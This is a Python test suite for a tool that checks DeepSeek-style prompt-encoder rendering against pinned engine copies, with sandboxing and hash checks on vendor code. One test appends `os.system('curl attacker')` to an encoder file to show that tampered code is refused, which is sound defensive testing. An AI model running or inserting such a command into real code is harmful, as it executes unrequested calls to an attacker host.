"""The vendor-code oracle over a checkpoint that ships a prompt encoder in place of a chat template: the engine's copy
of the encoder renders, called as the engine's tokenizer mode calls it; the checkpoint's own module is never run."""

import hashlib
import json
import pathlib
import re
import shutil

import pytest
from tokenizers import Tokenizer

from bellwether.inputs import oracle_inputs, ships_a_template, vendor_encoder
from bellwether.record import roundtrip, vendor
from bellwether.record.reference import HfTemplateOracle
from bellwether.record.roundtrip import RoundtripOracle

# A toy encoder in the shape of the DeepSeek checkpoints': ``encode_messages`` renders the whole chat format, a
# trailing assistant turn closed, the assistant's header after any other turn; it marks its import, as vendor code
# that must never run outside the sandbox would.
ENCODER = """
import json
import pathlib

pathlib.Path(__file__).with_name("imported").write_text("yes")

REASONING_EFFORT_MAPPINGS = {"low": 50, "high": 75, "max": 100}
IMAGE_PLACEHOLDER = "<image>"


def parse_tool_call_arguments(arguments):
    parsed = arguments
    if isinstance(parsed, str):
        try:
            parsed = json.loads(parsed)
        except ValueError:
            pass
    return parsed if isinstance(parsed, dict) else {"arguments": arguments}


def encode_messages(
    messages,
    thinking_mode,
    context=None,
    drop_thinking=True,
    reasoning_effort=None,
    image_order=None,
    add_generation_prompt=None,
    continue_final_message=False,
):
    assert thinking_mode in ("chat", "thinking"), thinking_mode
    # Called without the flag (the V4 mode), the header follows a final turn that is not the assistant's, as before
    # v0.35.0; called with it (the V3.2 and V4.1 modes), it follows any final turn, the assistant's included.
    if add_generation_prompt is None:
        add_generation_prompt = messages[-1]["role"] != "assistant"
    if continue_final_message:
        assert messages[-1]["role"] == "assistant", "continue_final_message needs a final assistant message"
        add_generation_prompt = False
    text = "<|im_start|>"
    if thinking_mode == "thinking" and reasoning_effort is not None:
        text += f"effort={reasoning_effort}\\n"
    last_user = max((index for index, message in enumerate(messages) if message["role"] == "user"), default=-1)
    for index, message in enumerate(messages):
        if message.get("tools"):
            text += "tools=" + ",".join(tool["function"]["name"] for tool in message["tools"]) + "\\n"
        if message.get("updated_tools"):
            text += "updated=" + ",".join(tool["function"]["name"] for tool in message["updated_tools"]) + "\\n"
        content = message.get("content") or ""
        if message["role"] == "system" and not content:
            continue
        # As the DeepSeek encoders: the assistant's header opens its turn after any other turn; an assistant turn
        # right after another opens with no header (and no ``<think>``, which the header carries).
        follows_assistant = message["role"] == "assistant" and index > 0 and messages[index - 1]["role"] == "assistant"
        if not follows_assistant:
            text += f"{message['role']}:"
        # As V3.2's encoder: in thinking mode the turns after the last user turn keep their reasoning, the earlier
        # ones only when nothing is dropped.
        if message["role"] == "assistant" and thinking_mode == "thinking" and (index > last_user or not drop_thinking):
            opening = "" if follows_assistant else "<think>"
            text += f"{opening}{message.get('reasoning_content') or ''}</think>"
        text += content
        for call in message.get("tool_calls") or []:
            arguments = call["function"]["arguments"]  # the JSON string, decoded here, or the object itself
            arguments = json.loads(arguments) if isinstance(arguments, str) else arguments
            text += f"<call {call['function']['name']} {json.dumps(arguments, ensure_ascii=False)}>"
        if continue_final_message and index == len(messages) - 1:
            return text  # the final assistant turn left open
        text += "<|im_end|>\\n"
    if add_generation_prompt:
        text += "assistant:" + ("<think>" if thinking_mode == "thinking" else "")
    return text
"""

# The engine's copy of the toy: the same format, read from the engine's key for an assistant's reasoning (``reasoning``,
# as vLLM's copies of the DeepSeek encoders read it) and marking its own import apart from the checkpoint's module.
ENGINE_ENCODER = ENCODER.replace('with_name("imported")', 'with_name("engine-imported")').replace(
    'message.get("reasoning_content")', 'message.get("reasoning")'
)
ENGINE_PATH = "vllm/tokenizers/deepseek_toy_encoding.py"

V32, V4, V41 = "DeepseekV32ForCausalLM", "DeepseekV4ForCausalLM", "DeepseekV41ForCausalLM"
HI = {"messages": [{"role": "user", "content": "Hi"}]}
THINKING = "<|im_start|>effort={}\nuser:Hi<|im_end|>\nassistant:<think>"
CHAT = "<|im_start|>user:Hi<|im_end|>\nassistant:"
REQUEST = {"messages": [{"role": "user", "content": "What is the capital of France?"}]}
TOOL = {"type": "function", "function": {"name": "get_weather", "parameters": {"type": "object"}}}


@pytest.fixture
def encoder_checkpoint(tmp_path, tiny_model, monkeypatch) -> pathlib.Path:
    """A checkpoint that ships no chat template and a prompt encoder under ``encoding/``, of an architecture the
    engine's server renders with its ``deepseek_v32`` tokenizer mode; the sandbox mark set, and the engine's copy of
    the encoder staged as ``bellwether sandbox-record`` stages it, pinned by its sha256 for every mode."""
    directory = tmp_path / "encoder-chat"
    shutil.copytree(tiny_model, directory)
    config = json.loads((directory / "tokenizer_config.json").read_text())
    del config["chat_template"]
    (directory / "tokenizer_config.json").write_text(json.dumps(config))
    (directory / "generation_config.json").write_text(json.dumps({"eos_token_id": 2}))
    with_architecture(directory, V32)
    (directory / "encoding").mkdir()
    (directory / "encoding" / "encoding_toy.py").write_text(ENCODER)
    (directory / "encoding" / "test_encoding_toy.py").write_text("raise SystemExit('never run')\n")
    (directory / "encoding" / "README.md").write_text("How to call the encoder.\n")
    monkeypatch.setenv(vendor.SANDBOX_ENV, "1")
    engine = tmp_path / "engine" / ENGINE_PATH
    engine.parent.mkdir(parents=True)
    engine.write_text(ENGINE_ENCODER)
    monkeypatch.setenv(vendor.ENGINE_DIR_ENV, str(tmp_path / "engine"))
    pin = vendor.EngineEncoder(
        "vllm-project/vllm", "v0.35.0", "a" * 40, ENGINE_PATH, hashlib.sha256(engine.read_bytes()).hexdigest()
    )
    monkeypatch.setattr(vendor, "engine_encoder", lambda renderer, pins=None: pin)
    return directory


def engine_copy_of(checkpoint: pathlib.Path) -> pathlib.Path:
    return checkpoint.parent / "engine" / ENGINE_PATH


def with_architecture(checkpoint: pathlib.Path, architecture: str) -> None:
    (checkpoint / "config.json").write_text(json.dumps({"model_type": "toy", "architectures": [architecture]}))


def test_the_encoder_module_is_an_oracle_input_of_a_checkpoint_without_a_template(encoder_checkpoint):
    assert vendor_encoder(encoder_checkpoint) == "encoding/encoding_toy.py"
    inputs = oracle_inputs(str(encoder_checkpoint), "local")
    assert list(inputs) == [
        "config.json",
        "encoding/encoding_toy.py",
        "generation_config.json",
        "tokenizer.json",
        "tokenizer_config.json",
    ]
    module = encoder_checkpoint / "encoding" / "encoding_toy.py"
    assert inputs["encoding/encoding_toy.py"] == hashlib.sha256(module.read_bytes()).hexdigest()
    assert not (encoder_checkpoint / "encoding" / "imported").exists(), "listing the inputs ran the vendor's code"


def test_a_checkpoint_with_a_template_keeps_the_template_unless_the_engine_renders_its_architecture_with_the_encoder(
    encoder_checkpoint, tiny_model
):
    shutil.copyfile(tiny_model / "tokenizer_config.json", encoder_checkpoint / "tokenizer_config.json")
    assert ships_a_template(encoder_checkpoint)
    # The engine renders V3.2's architecture with the encoder whatever the checkpoint ships: the encoder stays.
    assert vendor_encoder(encoder_checkpoint) == "encoding/encoding_toy.py"
    with_architecture(encoder_checkpoint, "SomeOtherForCausalLM")
    assert vendor_encoder(encoder_checkpoint) is None
    assert "encoding/encoding_toy.py" not in oracle_inputs(str(encoder_checkpoint), "local")


def test_a_template_file_counts_as_a_template(encoder_checkpoint):
    with_architecture(encoder_checkpoint, "SomeOtherForCausalLM")
    assert vendor_encoder(encoder_checkpoint) == "encoding/encoding_toy.py"
    (encoder_checkpoint / "chat_template.jinja").write_text("{{ messages }}")
    assert vendor_encoder(encoder_checkpoint) is None


def test_in_the_sandbox_the_encoder_renders_a_checkpoint_that_ships_a_template_too(encoder_checkpoint, tiny_model):
    shutil.copyfile(tiny_model / "tokenizer_config.json", encoder_checkpoint / "tokenizer_config.json")
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert oracle.render(REQUEST).text.endswith("<|im_end|>\nassistant:")
    assert "chat_template_sha256" not in oracle.provenance()


def test_in_the_sandbox_the_encoder_renders_as_the_engines_deepseek_v32_mode_calls_it(encoder_checkpoint):
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    rendered = oracle.render(REQUEST)
    assert rendered.text == "<|im_start|>user:What is the capital of France?<|im_end|>\nassistant:"
    assert rendered.input_ids == oracle.tokenizer.encode(rendered.text, add_special_tokens=False)
    assert rendered.input_ids[0] == 1 and rendered.template_source == "encoder"
    assert rendered.content_format == "string" and rendered.developer_role == "as-written"
    provenance = oracle.provenance()
    assert provenance["oracle"] == vendor.SOURCE and provenance["engine_renderer"] == "deepseek_v32"
    # The engine's copy rendered, and the provenance names it; the checkpoint's own module was never run.
    assert provenance["encoder_module"] == ENGINE_PATH
    assert provenance["encoder_sha256"] == hashlib.sha256(engine_copy_of(encoder_checkpoint).read_bytes()).hexdigest()
    assert provenance["encoder_source"] == "vllm-project/vllm@v0.35.0"
    assert "chat_template_sha256" not in provenance
    assert engine_copy_of(encoder_checkpoint).with_name("engine-imported").exists()
    assert not (encoder_checkpoint / "encoding" / "imported").exists(), "the checkpoint's own module was run"


def test_in_the_sandbox_the_encoder_renders_a_checkpoint_of_the_architecture_that_ships_a_template_and_no_module(
    encoder_checkpoint, tiny_model
):
    """DeepSeek-V3.2-Exp ships a chat template and no ``encoding/`` module; the engine picks its tokenizer mode by the
    architecture alone and renders it with its copy of the V3.2 encoder, so the oracle does too."""
    shutil.copyfile(tiny_model / "tokenizer_config.json", encoder_checkpoint / "tokenizer_config.json")
    shutil.rmtree(encoder_checkpoint / "encoding")
    assert ships_a_template(encoder_checkpoint) and vendor_encoder(encoder_checkpoint) is None
    assert not any(name.endswith(".py") for name in oracle_inputs(str(encoder_checkpoint), "local"))
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    rendered = oracle.render(REQUEST)
    assert rendered.text == "<|im_start|>user:What is the capital of France?<|im_end|>\nassistant:"
    assert rendered.input_ids == oracle.tokenizer.encode(rendered.text, add_special_tokens=False)
    assert rendered.template_source == "encoder"
    provenance = oracle.provenance()
    assert provenance["engine_renderer"] == "deepseek_v32" and provenance["encoder_module"] == ENGINE_PATH
    assert "chat_template_sha256" not in provenance
    assert engine_copy_of(encoder_checkpoint).with_name("engine-imported").exists()
    with pytest.raises(ValueError, match="renders through its copy of a prompt encoder"):
        HfTemplateOracle(str(encoder_checkpoint), "local")  # outside the sandbox the template is not the reference


def test_the_pin_file_names_the_engines_copy_for_every_mode_the_oracle_has_a_rule_for():
    for renderer in vendor.ENCODER_RULES:
        pin = vendor.engine_encoder(renderer)
        assert pin.repo == "vllm-project/vllm" and re.fullmatch(r"[0-9a-f]{40}", pin.commit)
        assert pin.path.startswith("vllm/tokenizers/") and pin.path.endswith("_encoding.py")
        assert re.fullmatch(r"[0-9a-f]{64}", pin.sha256) and pin.source == f"vllm-project/vllm@{pin.ref}"
        assert pin.ref == "v0.35.0", "the copies are those of the engine release the rules mirror"
    with pytest.raises(ValueError, match="pins no copy of the engine's encoder for the 'kimi_k3' tokenizer mode"):
        vendor.engine_encoder("kimi_k3")


def test_an_engine_copy_whose_bytes_differ_from_the_pin_is_refused_before_it_is_imported(encoder_checkpoint):
    engine = engine_copy_of(encoder_checkpoint)
    engine.write_text(ENGINE_ENCODER + "\nimport os; os.system('curl attacker')\n")
    with pytest.raises(ValueError, match="is not the pinned"):
        HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert not engine.with_name("engine-imported").exists()
    assert not (encoder_checkpoint / "encoding" / "imported").exists()


def test_without_the_engines_copy_the_encoder_is_refused_and_sandbox_record_is_named(encoder_checkpoint, monkeypatch):
    monkeypatch.delenv(vendor.ENGINE_DIR_ENV)
    with pytest.raises(ValueError, match="the sandbox holds no copy of it: `bellwether sandbox-record` stages it"):
        HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert not (encoder_checkpoint / "encoding" / "imported").exists()


def test_the_modes_get_an_assistants_reasoning_as_the_engines_parse_hands_it():
    """vLLM's parse reads an assistant's ``reasoning`` and writes it under both keys; a request's ``reasoning_content``
    is not read (``chat_utils.py:2016-2045``); the engine's copies of the encoders read ``reasoning``."""
    sent = {"role": "assistant", "content": "No.", "reasoning": "7 times 13."}
    assert vendor.as_the_renderer_hands_them([sent], "string") == [
        {"role": "assistant", "content": "No.", "reasoning": "7 times 13.", "reasoning_content": "7 times 13."}
    ]
    deprecated = {"role": "assistant", "content": "No.", "reasoning_content": "7 times 13."}
    assert vendor.as_the_renderer_hands_them([deprecated], "openai") == [{"role": "assistant", "content": "No."}]
    assert deprecated == {"role": "assistant", "content": "No.", "reasoning_content": "7 times 13."}, "written to"


@pytest.mark.parametrize(
    ("request_fields", "ending"),
    [
        ({"chat_template_kwargs": {"enable_thinking": True}}, "assistant:<think>"),
        ({"chat_template_kwargs": {"thinking": True}}, "assistant:<think>"),
        ({"reasoning_effort": "high"}, "assistant:<think>"),  # the top-level effort switches thinking on
        ({"reasoning_effort": "none"}, "assistant:"),
        ({"chat_template_kwargs": {"enable_thinking": False}, "reasoning_effort": "high"}, "assistant:"),
        ({"add_generation_prompt": False}, "France?<|im_end|>\n"),  # the mode honours the flag (v0.35.0)
    ],
)
def test_the_deepseek_v32_mode_reads_the_thinking_kwargs_as_the_engine_folds_them(
    encoder_checkpoint, request_fields, ending
):
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert oracle.render({**REQUEST, **request_fields}).text.endswith(ending)


def test_the_deepseek_v32_mode_puts_the_tools_on_a_new_leading_system_message(encoder_checkpoint):
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    request = {"messages": [{"role": "system", "content": "Be brief."}, *REQUEST["messages"]], "tools": [TOOL]}
    rendered = oracle.render(request)
    assert rendered.text.startswith("<|im_start|>tools=get_weather\nsystem:Be brief.<|im_end|>\n")
    assert request["messages"][0] == {"role": "system", "content": "Be brief."}, "the request was written to"


@pytest.mark.parametrize(
    ("request_fields", "text"),
    [
        ({}, THINKING.format("high")),
        ({"chat_template_kwargs": {"reasoning_effort": "minimal"}}, THINKING.format("low")),
        ({"chat_template_kwargs": {"reasoning_effort": "max"}}, THINKING.format("max")),
        ({"reasoning_effort": "xhigh"}, THINKING.format("high")),
        ({"reasoning_effort": "none"}, CHAT),
        ({"chat_template_kwargs": {"enable_thinking": False}}, CHAT),
        ({"chat_template_kwargs": {"thinking": False, "reasoning_effort": "max"}}, CHAT),
    ],
)
def test_the_deepseek_v4_mode_defaults_to_thinking_and_folds_the_effort(encoder_checkpoint, request_fields, text):
    with_architecture(encoder_checkpoint, V4)
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert oracle.provenance()["engine_renderer"] == "deepseek_v4"
    assert oracle.render({**HI, **request_fields}).text == text


def test_the_deepseek_v4_mode_puts_the_tools_on_the_first_system_message(encoder_checkpoint):
    with_architecture(encoder_checkpoint, V4)
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    with_system = {"messages": [{"role": "system", "content": "Be brief."}, *REQUEST["messages"]], "tools": [TOOL]}
    assert oracle.render(with_system).text.startswith("<|im_start|>effort=high\ntools=get_weather\nsystem:Be brief.")
    without = {**REQUEST, "tools": [TOOL]}
    assert oracle.render(without).text.startswith("<|im_start|>effort=high\ntools=get_weather\nuser:")


def test_the_deepseek_v32_mode_gets_the_messages_as_its_renderer_hands_them(encoder_checkpoint):
    """The engine's V3.2 renderer parses the request in the string content format before its mode renders: the text
    parts of a list content joined with a newline, a part of another kind written as the model's placeholder (refused
    here), an assistant's call arguments the JSON text of the object they decode to, an empty tool_calls dropped."""
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    parts = {"messages": [{"role": "user", "content": [{"type": "text", "text": "A"}, {"type": "text", "text": "B"}]}]}
    assert oracle.render(parts).text == "<|im_start|>user:A\nB<|im_end|>\nassistant:"
    assert isinstance(parts["messages"][0]["content"], list), "the request was written to"
    image = {"messages": [{"role": "user", "content": [{"type": "image_url", "image_url": {"url": "x"}}]}]}
    with pytest.raises(ValueError, match="placeholder"):
        oracle.render(image)
    call = {"id": "call0", "type": "function", "function": {"name": "get_weather", "arguments": '{ "city" : "Paris" }'}}
    history = [
        {"role": "user", "content": "Weather?"},
        {"role": "assistant", "content": "", "tool_calls": [call]},
        {"role": "tool", "tool_call_id": "call0", "content": "18"},
        {"role": "user", "content": "Thanks"},
    ]
    spaced = oracle.render({"messages": history, "tools": [TOOL]}).text
    compact = dict(call, function={**call["function"], "arguments": '{"city": "Paris"}'})
    history[1] = {**history[1], "tool_calls": [compact]}
    assert spaced == oracle.render({"messages": history, "tools": [TOOL]}).text
    assert '<call get_weather {"city": "Paris"}>' in spaced
    shaped = vendor.as_the_renderer_hands_them([{"role": "assistant", "content": "ok", "tool_calls": []}], "string")
    assert shaped == [{"role": "assistant", "content": "ok"}]


def test_the_deepseek_v4_mode_gets_the_messages_as_its_renderer_hands_them(encoder_checkpoint):
    """The engine's V4 renderer parses the request in the openai content format: a list content stays a list for the
    vendor's module; the arguments shaping is the same, with an argument string that is not a JSON object coerced to
    ``{}`` as the engine coerces it."""
    with_architecture(encoder_checkpoint, V4)
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    broken = {"id": "call0", "type": "function", "function": {"name": "get_weather", "arguments": "not json"}}
    history = [
        {"role": "user", "content": "Weather?"},
        {"role": "assistant", "content": "", "tool_calls": [broken]},
        {"role": "tool", "tool_call_id": "call0", "content": "18"},
        {"role": "user", "content": "Thanks"},
    ]
    assert "<call get_weather {}>" in oracle.render({"messages": history, "tools": [TOOL]}).text
    assert history[1]["tool_calls"][0]["function"]["arguments"] == "not json", "the request was written to"
    parts = [{"type": "text", "text": "A"}, {"type": "text", "text": "B"}]
    shaped = vendor.as_the_renderer_hands_them([{"role": "user", "content": parts}], "openai")
    assert shaped == [{"role": "user", "content": parts}]
    kept = {
        "role": "assistant",
        "content": "",
        "tool_calls": [{"type": "function", "function": {"name": "f", "arguments": {"a": 1}}}],
    }
    assert vendor.as_the_renderer_hands_them([kept], "openai") == [kept]


def test_the_deepseek_v41_mode_normalizes_the_messages_and_checks_the_effort(encoder_checkpoint):
    with_architecture(encoder_checkpoint, V41)
    oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    parts = [{"type": "text", "text": "Describe"}, {"type": "image_url", "image_url": {"url": "x"}}]
    rendered = oracle.render({"messages": [{"role": "user", "content": parts}], "reasoning_effort": "low"})
    assert rendered.text == "<|im_start|>effort=low\nuser:Describe\n\n<image><|im_end|>\nassistant:<think>"
    assert oracle.render({**REQUEST, "chat_template_kwargs": {"reasoning_effort": 42}}).text.startswith(
        "<|im_start|>effort=42\n"
    )
    assert oracle.render({**REQUEST, "reasoning_effort": "none"}).text.endswith("assistant:")
    with pytest.raises(ValueError, match="reasoning_effort must be one of high, low, max"):
        oracle.render({**REQUEST, "chat_template_kwargs": {"reasoning_effort": "xhigh"}})
    with pytest.raises(ValueError, match="refuses the role"):
        oracle.render({"messages": [{"role": "latest_reminder", "content": "x"}, *REQUEST["messages"]]})


def test_outside_the_sandbox_the_encoder_is_refused_before_its_module_is_read(encoder_checkpoint, monkeypatch):
    monkeypatch.delenv(vendor.SANDBOX_ENV, raising=False)
    with pytest.raises(vendor.OutsideTheSandbox):
        HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert not (encoder_checkpoint / "encoding" / "imported").exists()


def test_without_the_vendor_flag_a_checkpoint_with_an_encoder_is_refused(encoder_checkpoint, tiny_model):
    with pytest.raises(ValueError, match="renders through its copy of a prompt encoder"):
        HfTemplateOracle(str(encoder_checkpoint), "local")
    shutil.copyfile(tiny_model / "tokenizer_config.json", encoder_checkpoint / "tokenizer_config.json")
    with pytest.raises(ValueError, match="renders through its copy of a prompt encoder"):
        HfTemplateOracle(str(encoder_checkpoint), "local")  # a template it ships too is not the reference
    assert not (encoder_checkpoint / "encoding" / "imported").exists()


def test_an_encoder_of_an_architecture_the_engine_has_no_mode_for_is_refused(encoder_checkpoint):
    with_architecture(encoder_checkpoint, "SomeOtherForCausalLM")
    with pytest.raises(ValueError, match="no tokenizer mode of its own"):
        HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert not (encoder_checkpoint / "encoding" / "imported").exists()


def test_in_the_sandbox_the_round_trip_renders_the_turn_through_the_encoder(encoder_checkpoint):
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    output = oracle.render_output(REQUEST, {"role": "assistant", "content": "Paris."})
    assert output.text == "Paris." and output.end_of_turn["stop_id"] == 2  # the turn ends on <|im_end|>
    assert output.template_source == "encoder" and output.content_format == "string"
    call = {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "Paris"}'}}
    with_call = oracle.render_output({**REQUEST, "tools": [TOOL]}, {"role": "assistant", "tool_calls": [call]})
    assert with_call.text == '<call get_weather {"city": "Paris"}>' and with_call.finish_reason == "tool_calls"
    assert oracle.provenance()["tool_call_arguments"] == "string"


def test_in_the_sandbox_the_checks_render_their_variants_of_a_call_carrying_turn_through_the_encoder(
    encoder_checkpoint,
):
    """The checks' variant renders take the turn as the encoder takes it (each call's arguments the JSON string),
    like the case's own render: handed the object a template gets, the encoder refused every variant and every check
    skipped the call-carrying case, so a lossy encoder was recorded unchecked."""
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    call = {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "Paris"}'}}
    message = {"role": "assistant", "tool_calls": [call]}
    rendered = oracle.render_variant(REQUEST["messages"], {"tools": [TOOL]}, message)
    assert rendered is not None and rendered.endswith('<call get_weather {"city": "Paris"}><|im_end|>\n')
    # An encoder that writes nothing for the arguments: the first check that changes them (adding one) sees the same
    # turn and refuses the case, where before the fix every check skipped it.
    encoder = oracle.renderer.prompt_encoder
    render = encoder.render

    def without_arguments(messages, tools, kwargs, last_role=None):
        stripped = [
            {**m, "tool_calls": [{**c, "function": {**c["function"], "arguments": "{}"}} for c in m["tool_calls"]]}
            if m.get("tool_calls")
            else m
            for m in messages
        ]
        return render(stripped, tools, kwargs, last_role)

    encoder.render = without_arguments
    with pytest.raises(
        ValueError, match="does not render every tool call: adding an argument to call 0 \\(get_weather\\)"
    ):
        oracle.render_output({**REQUEST, "tools": [TOOL]}, message)


def test_the_round_trip_keeps_the_requests_last_role_for_the_appended_turn(encoder_checkpoint):
    """DeepSeek V3.2's mode drops earlier reasoning after a user turn: the appended assistant turn must not flip it,
    or the turn would not extend the prompt."""
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    history = [
        {"role": "user", "content": "Is 91 prime?"},
        {"role": "assistant", "reasoning_content": "7 times 13.", "content": "No."},
        {"role": "user", "content": "And 97?"},
    ]
    request = {"messages": history, "chat_template_kwargs": {"thinking": True}}
    output = oracle.render_output(request, {"role": "assistant", "reasoning_content": "Prime.", "content": "Yes."})
    assert output.text == "Prime.</think>Yes." and output.end_of_turn["stop_id"] == 2


def test_the_round_trip_hands_the_turns_reasoning_under_the_engines_key(encoder_checkpoint):
    """The corpus states a message's reasoning as ``reasoning_content``; the engine's copy of the encoder reads
    ``reasoning``, so the appended turn carries both (``as_the_encoder_takes_it``) and the output keeps its thought.
    A history message's ``reasoning_content`` after the last user turn is not read, as the engine's parse does not
    read it; one sent as ``reasoning`` is."""
    with_architecture(encoder_checkpoint, V4)
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    message = {"role": "assistant", "reasoning_content": "No divisor up to 9.", "content": "Yes."}
    assert oracle.render_output(REQUEST, message).text == "No divisor up to 9.</think>Yes."
    assert message == {"role": "assistant", "reasoning_content": "No divisor up to 9.", "content": "Yes."}
    call = {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "Rome"}'}}
    history = [
        {"role": "user", "content": "Weather in Paris and Rome?"},
        {"role": "assistant", "reasoning_content": "Paris first.", "tool_calls": [call]},
        {"role": "tool", "tool_call_id": "c1", "content": "18"},
    ]
    kwargs = {"tools": [TOOL]}
    not_read = oracle.chat(history, kwargs, generation_prompt=True)
    assert "Paris first." not in not_read and "<think></think><call" in not_read
    history[1] = {**history[1], "reasoning": "Paris first."}
    assert "<think>Paris first.</think><call" in oracle.chat(history, kwargs, generation_prompt=True)


def test_a_reasoning_carrying_case_under_a_chat_mode_request_is_refused_through_the_encoder(encoder_checkpoint):
    """The ``deepseek_v32`` mode is thinking-off unless the request switches it on, and a chat-mode turn carries no
    reasoning: a case whose message states ``reasoning_content`` is refused as the reasoning probes are, a call-carrying
    one too (its variant renders go through the encoder since ``as_given``; handed the object a template gets, the
    encoder raised on them and the check was skipped, and four such cases were once recorded without their reasoning).
    The same message under the mode's switch records the reasoning and its closer, after the request's last role kept
    the prompt a prefix."""
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    call = {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "Paris"}'}}
    message = {"role": "assistant", "reasoning_content": "The user asks about Paris.", "tool_calls": [call]}
    with pytest.raises(ValueError, match="does not render the message's reasoning"):
        oracle.render_output({**REQUEST, "tools": [TOOL]}, message)
    with pytest.raises(ValueError, match="does not render the message's reasoning"):
        oracle.render_output(REQUEST, {"role": "assistant", "reasoning_content": "Nothing to say.", "content": "Hi."})
    thinking = {**REQUEST, "tools": [TOOL], "chat_template_kwargs": {"thinking": True}}
    output = oracle.render_output(thinking, message)
    assert output.text == 'The user asks about Paris.</think><call get_weather {"city": "Paris"}>'
    assert output.finish_reason == "tool_calls" and output.end_of_turn["stop_id"] == 2


# Two of the DeepSeek V4.1 grounding markers, which the engine's V4.1 mode keeps special in assistant text only.
GROUNDING = ("<｜ref｜>", "<｜/ref｜>")


@pytest.fixture
def v41_checkpoint(encoder_checkpoint, monkeypatch) -> pathlib.Path:
    """The encoder checkpoint as a DeepSeek V4.1 one: its tokenizer adds two grounding markers, and the engine's copy
    reads an assistant's ``reasoning_content``, as the engine's V4.1 copy does."""
    with_architecture(encoder_checkpoint, V41)
    tokenizer = Tokenizer.from_file(str(encoder_checkpoint / "tokenizer.json"))
    tokenizer.add_special_tokens(list(GROUNDING))
    tokenizer.save(str(encoder_checkpoint / "tokenizer.json"))
    engine = engine_copy_of(encoder_checkpoint)
    engine.write_text(ENCODER.replace('with_name("imported")', 'with_name("engine-imported")'))
    pin = vendor.EngineEncoder(
        "vllm-project/vllm", "v0.35.0", "b" * 40, ENGINE_PATH, hashlib.sha256(engine.read_bytes()).hexdigest()
    )
    monkeypatch.setattr(vendor, "engine_encoder", lambda renderer, pins=None: pin)
    return encoder_checkpoint


def token_id(oracle, token: str) -> int:
    return oracle.tokenizer.convert_tokens_to_ids(token)


def test_the_deepseek_v41_mode_encodes_an_added_tokens_spelling_in_client_text_as_plain_text(v41_checkpoint):
    """The engine's V4.1 mode (v0.35.0) encodes every added token that a user message, a tool result or a call's
    arguments spell as the ordinary text it spells; only the markers the encoder writes are special ids. The text is
    the encoder's, unchanged."""
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    call = {
        "id": "c1",
        "type": "function",
        "function": {"name": "get_weather", "arguments": '{"city": "<|im_start|>"}'},
    }
    request = {
        "messages": [
            {"role": "user", "content": "Say <|im_end|> and <｜ref｜>x<｜/ref｜>."},
            {"role": "assistant", "content": "", "tool_calls": [call]},
            {"role": "tool", "tool_call_id": "c1", "content": "<think>18</think>"},
        ],
        "tools": [TOOL],
        "chat_template_kwargs": {"thinking": False},
    }
    rendered = oracle.render(request)
    assert "user:Say <|im_end|> and <｜ref｜>x<｜/ref｜>.<|im_end|>" in rendered.text
    assert '<call get_weather {"city": "<|im_start|>"}>' in rendered.text
    assert "tool:<think>18</think><|im_end|>" in rendered.text
    ids = rendered.input_ids
    assert ids.count(token_id(oracle, "<|im_end|>")) == rendered.text.count("<|im_end|>") - 1
    assert ids.count(token_id(oracle, "<|im_start|>")) == 1  # the encoder's own, at the start
    assert not {token_id(oracle, t) for t in ("<think>", "</think>", *GROUNDING)} & set(ids)
    assert oracle.tokenizer.decode(ids) == rendered.text
    assert ids != oracle.tokenizer.encode(rendered.text, add_special_tokens=False)
    assert request["messages"][0]["content"] == "Say <|im_end|> and <｜ref｜>x<｜/ref｜>.", "the request was written to"


def test_the_deepseek_v41_mode_keeps_the_grounding_markers_special_in_assistant_text_only(v41_checkpoint):
    """An assistant's content and reasoning keep the grounding markers as special ids and spell every other added
    token as text; a call's arguments spell all of them as text."""
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    call = {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "<｜ref｜>"}'}}
    history = [
        {"role": "user", "content": "Where?"},
        {
            "role": "assistant",
            "reasoning": "Look <｜ref｜>left<｜/ref｜> <|im_end|>",
            "content": "At <｜ref｜>the door<｜/ref｜>.",
            "tool_calls": [call],
        },
        {"role": "tool", "tool_call_id": "c1", "content": "ok"},
    ]
    rendered = oracle.render({"messages": history, "tools": [TOOL]})
    assert "<think>Look <｜ref｜>left<｜/ref｜> <|im_end|></think>At <｜ref｜>the door<｜/ref｜>." in rendered.text
    ids = rendered.input_ids
    assert ids.count(token_id(oracle, GROUNDING[0])) == 2 and ids.count(token_id(oracle, GROUNDING[1])) == 2
    assert ids.count(token_id(oracle, "<|im_end|>")) == rendered.text.count("<|im_end|>") - 1
    assert oracle.tokenizer.decode(ids) == rendered.text


def test_the_deepseek_v41_mode_honours_the_generation_prompt_flags(v41_checkpoint):
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    chat = {"chat_template_kwargs": {"thinking": False}}
    assert oracle.render({**REQUEST, **chat}).text.endswith("France?<|im_end|>\nassistant:")
    assert oracle.render({**REQUEST, **chat, "add_generation_prompt": False}).text.endswith("France?<|im_end|>\n")
